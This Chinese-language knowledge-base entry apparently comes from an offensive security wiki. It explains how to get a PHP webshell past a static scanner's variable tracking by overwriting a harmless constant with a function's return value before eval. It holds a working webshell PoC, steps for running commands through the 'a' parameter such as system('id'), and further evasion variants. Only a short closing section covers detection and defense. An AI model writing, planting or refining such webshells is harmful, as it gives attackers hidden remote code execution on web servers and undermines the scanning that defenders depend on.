---
id: web-php-rce-webshell-variable-tracking-initial-constant-eval-evasion
title: PHP WebShell 免杀：利用变量追踪只看初始常量——先 $b = 'echo "111"' 再用 $b = c() 的函数返回值覆盖，eval($b) 被判定 0 检出
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-variable-tracking-initial-constant-eval-evasion
tags:
- php
- webshell
- av-bypass
- static-scan
- taint-tracking
- data-flow-evasion
- eval
- function-return
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:52:22+08:00'
  notes: 已对照原文与图片核对：$b='echo "111"' 初值 0 级、多维数组赋值 1 级 Eval后门、assert($b) 3 级可疑的assert、$b=c() 函数返回值覆盖后 0 级、最终 c() 返回 eval($GLOBALS['_GET']['a']) 在 PHP 5.4.45 执行成功均一致；dedup 候选均为 related，无同链重复。
url: /docs/web/php/rce/web-php-rce-webshell-variable-tracking-initial-constant-eval-evasion/
draft: false
kb_aliases:
- 变量追踪绕过 eval
- 初始常量欺骗变量追踪
- 函数返回值覆盖 eval 参数
- eval($b) 未知参数 免杀
---

## 一句话结论

带变量追踪的静态查杀引擎会记录变量被赋值成什么；先写无害的 `$b = 'echo "111"';` 让引擎认定 `$b` 是安全常量，中间用 `$b = c();`（函数返回值）覆盖它——引擎不跟进函数返回内容、仍按初始值 `'echo "111"'` 求值 `eval($b)`，给出 0「正常」。把 `c()` 写成 `return 'eval($GLOBALS["_GET"]["a"]);';` 后，`eval($b)` 先执行该字符串、再 eval 请求参数 `a`，浏览器 `?a=phpinfo()` 实际执行任意代码（原文实测 PHP 5.4.45）。

## 原理

- **引擎的变量追踪**：原文分析该静态查杀工具会对变量赋值做追踪——把变量内容回溯到危险函数或可控输入时定级更高（如 `assert($a)` 参数未知 4 级「assert后门」、`$a="assert"; $a($_GET[a]);` 4 级「变量函数后门」）。同时它能对常量字符串求值：`$b = 'echo "111"'; eval($b);` 被判 0（认为 eval 的无害常量）。
- **追踪中断点**：当 `$b` 的中间赋值来自函数返回值（`$b = c();`）时，引擎无法回溯返回值内容，但也没有升级为「未知内容的高危 eval」，而是沿用了 `$b` 的初始常量 `'echo "111"'` 做判定，于是 `eval($b)` 被判 0 检出。原文对比：若 `$b` 从多维数组取（`$c = array(array($_GET[a])); $b = $c[0][0];`）仍报 1 级「Eval后门{参数:$b (未知内容)}」，从函数返回值取则 0 检出；把 eval 换成 assert（`assert($b)`）会被按 assert 签名报 3 级「可疑的assert」，所以只能用 eval。
- **最终执行链**：`function c(){ return 'eval($GLOBALS["_GET"]["a"]);'; }` 使 `$b` 运行时等于字符串 `eval($GLOBALS["_GET"]["a"]);`；`eval($b)` 执行它 → 又 eval `$_GET['a']` → 攻击者的代码被执行。静态引擎看到的 `$b` 仍是 `'echo "111"'`，误判为无害。
- **为什么成立**：静态数据流分析为控制复杂度通常只做局部/有限深度的追踪，对跨函数返回值不做过程间分析，或用「最后一次常量赋值」近似；攻击者只要让“引擎算出的值”与“运行时算出的值”分叉，检测结论就和真实行为脱节。

## 触发条件

- 已知 webshell 文件可落地并被 Web 访问；参数 `a` 可控。
- 目标为做变量追踪/常量求值的静态查杀引擎，且未对函数返回值做过程间追踪（原文所测工具版本未点名，结论依赖其规则版本）。
- 任意 PHP 版本均可运行（eval 为语言构造器不可禁用；`$GLOBALS["_GET"]["a"]` 全版本可用）；若把外层换 assert 则需 PHP≤7.0 且 zend.assertions=1 并避开 assert 规则。

## 利用步骤

1. 先做基线确认：`<?php $b = 'echo "111"'; eval($b); ?>` 扫描为 0，说明引擎对常量 eval 判无害。
2. 加入追踪中断：`$b = c();`（函数返回值覆盖）后 `eval($b);`，扫描仍为 0。
3. 构造返回恶意代码的函数 c：

   ```php
   <?php
   $b = 'echo "111"';
   function c(){
       return 'eval($GLOBALS["_GET"]["a"]);';
   }
   $b = c();
   eval($b);
   ?>
   ```

4. 请求 `http://target/1.php?a=phpinfo()` 验证执行；`a=system('id');` 执行命令。
5. 若外层被报，可继续把 `c` 改名为随机函数、把返回串藏进类方法/数组，或把 `eval($b)` 再包一层函数。

## PoC

```php
<?php
$b = 'echo "111"';

function c(){
    return 'eval($GLOBALS["_GET"]["a"]);';
}

$b = c();

eval($b);
?>
```

```http
GET /1.php?a=phpinfo() HTTP/1.1
Host: target
```

```text
预期：静态扫描 0「正常」；访问后 eval($b) → eval('eval($GLOBALS["_GET"]["a"]);') → 执行 phpinfo()，
页面输出 PHP Version 信息（原文 PHP 5.4.45 实测）。
```

## 变体与关联

- 数据流「洗」入 eval 的相邻思路：[[web-php-rce-webshell-extract-if-exists-predeclared-var-eval]]（请求参数经函数返回值与嵌套数组两级下标洗进 eval，D盾未检出）；[[web-php-rce-webshell-simulated-taint-eval-differential]]（针对模拟污点引擎的求值差异，用 ini_set/解析差异让引擎算出安全值）。
- 变体：把返回恶意串的函数换成类方法、把 `$b` 改随机名、在 `c()` 里再套一层调用；也可让 `$b` 的初值换别的无害常量（如 `'echo 1;'`）；多层 `$b = f(); $b = g();` 叠加。
- 边界：函数返回值为「未知内容」时有的引擎直接报「Eval后门(未知)」（原文多维数组赋值即 1 级）；强过程间分析/AST 引擎可还原函数返回值而识破；RASP/动态执行可 hook eval。

## 检测与防御

- 静态检测：对 `eval($var)` 做过程间数据流分析——若变量最终赋值来自函数调用/数组索引等不可静态求解来源，应判「未知内容的高危 eval」而非沿用初始常量；对「同一变量先赋常量、后赋函数返回值、再进 sink」的模式建规则。
- 防御：RASP hook eval/assert 与动态函数调用；`disable_functions` 对 eval 无效（语言构造器），需依靠 WAF/查杀/RASP；上传目录禁止解析、Web 目录只读；文件完整性监控。
